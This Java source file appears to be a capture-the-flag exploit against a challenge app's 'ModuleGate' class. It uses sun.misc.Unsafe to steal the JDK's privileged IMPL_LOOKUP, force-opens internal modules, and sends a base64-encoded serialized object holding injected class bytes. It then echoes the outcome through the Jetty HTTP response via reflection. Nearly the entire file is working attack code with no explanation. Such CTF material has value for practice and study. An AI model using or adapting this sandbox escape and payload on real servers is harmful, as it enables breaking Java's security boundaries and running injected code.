import java.lang.invoke.*;
import java.lang.reflect.*;
import java.util.*;

public class K {
    static StringBuilder sb = new StringBuilder();
    static void out(String s) {
        try {
            Object conn = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
            Object ch = conn.getClass().getMethod("getHttpChannel").invoke(conn);
            Object resp = ch.getClass().getMethod("getResponse").invoke(ch);
            resp.getClass().getMethod("setStatus", int.class).invoke(resp, 200);
            resp.getClass().getMethod("setContentType", String.class).invoke(resp, "text/plain;charset=utf-8");
            Object w = resp.getClass().getMethod("getWriter").invoke(resp);
            w.getClass().getMethod("print", String.class).invoke(w, s);
            w.getClass().getMethod("flush").invoke(w);
        } catch (Throwable t) { }
    }
    public static void open() {
        String step = "start";
        try {
            Class<?> gate = Class.forName("ctf.blueshark.book.ModuleGate");
            Class<?> uc = Class.forName("sun.misc.Unsafe");
            Field uf = uc.getDeclaredField("theUnsafe");
            uf.setAccessible(true);
            Object unsafe = uf.get(null);
            Field implF = Class.forName("java.lang.invoke.MethodHandles$Lookup").getDeclaredField("IMPL_LOOKUP");
            Object base = uc.getMethod("staticFieldBase", Field.class).invoke(unsafe, implF);
            long off = ((Long) uc.getMethod("staticFieldOffset", Field.class).invoke(unsafe, implF)).longValue();
            Object implLookup = uc.getMethod("getObject", Object.class, long.class).invoke(unsafe, base, Long.valueOf(off));
            Method addOpens = Module.class.getDeclaredMethod("implAddOpens", String.class, Module.class);
            MethodHandle mh = (MethodHandle) implLookup.getClass().getMethod("unreflect", Method.class).invoke(implLookup, addOpens);
            Module bm = Class.forName("jdk.internal.access.SharedSecrets").getModule();
            mh.invokeWithArguments(Arrays.asList(bm, "jdk.internal.access", gate.getModule()));
            mh.invokeWithArguments(Arrays.asList(bm, "jdk.internal.access", K.class.getModule()));
            step = "opened";

            byte[] raw = java.util.Base64.getMimeDecoder().decode("rO0ABXNyABpjdGYuYmx1ZXNoYXJrLmJvb2suQ2FycmllcgAAAAAAAAABAgABWwAEY29kZXQAAltCeHB1cgACW0Ks8xf4BghU4AIAAHhwAAAA3sr+ur4AAAA3AA4KAAIAAwcABAwABQAGAQAQamF2YS9sYW5nL09iamVjdAEABjxpbml0PgEAAygpVgcACAEAAU4BAARDb2RlAQAPTGluZU51bWJlclRhYmxlAQAEb3BlbgEAClNvdXJjZUZpbGUBAAZOLmphdmEAIQAHAAIAAAAAAAIAAQAFAAYAAQAJAAAAHQABAAEAAAAFKrcAAbEAAAABAAoAAAAGAAEAAAABAAkACwAGAAEACQAAABkAAAAAAAAAAbEAAAABAAoAAAAGAAEAAAABAAEADAAAAAIADQ==");
            Object res = gate.getMethod("examine", byte[].class).invoke(null, (Object) raw);
            step = "examine=" + res;
            sb.append("OK ").append(step);
        } catch (Throwable t) {
            sb.append("FAIL@").append(step).append(" ").append(t.getClass().getName()).append(": ").append(t.getMessage());
        }
        out(sb.toString());
    }
}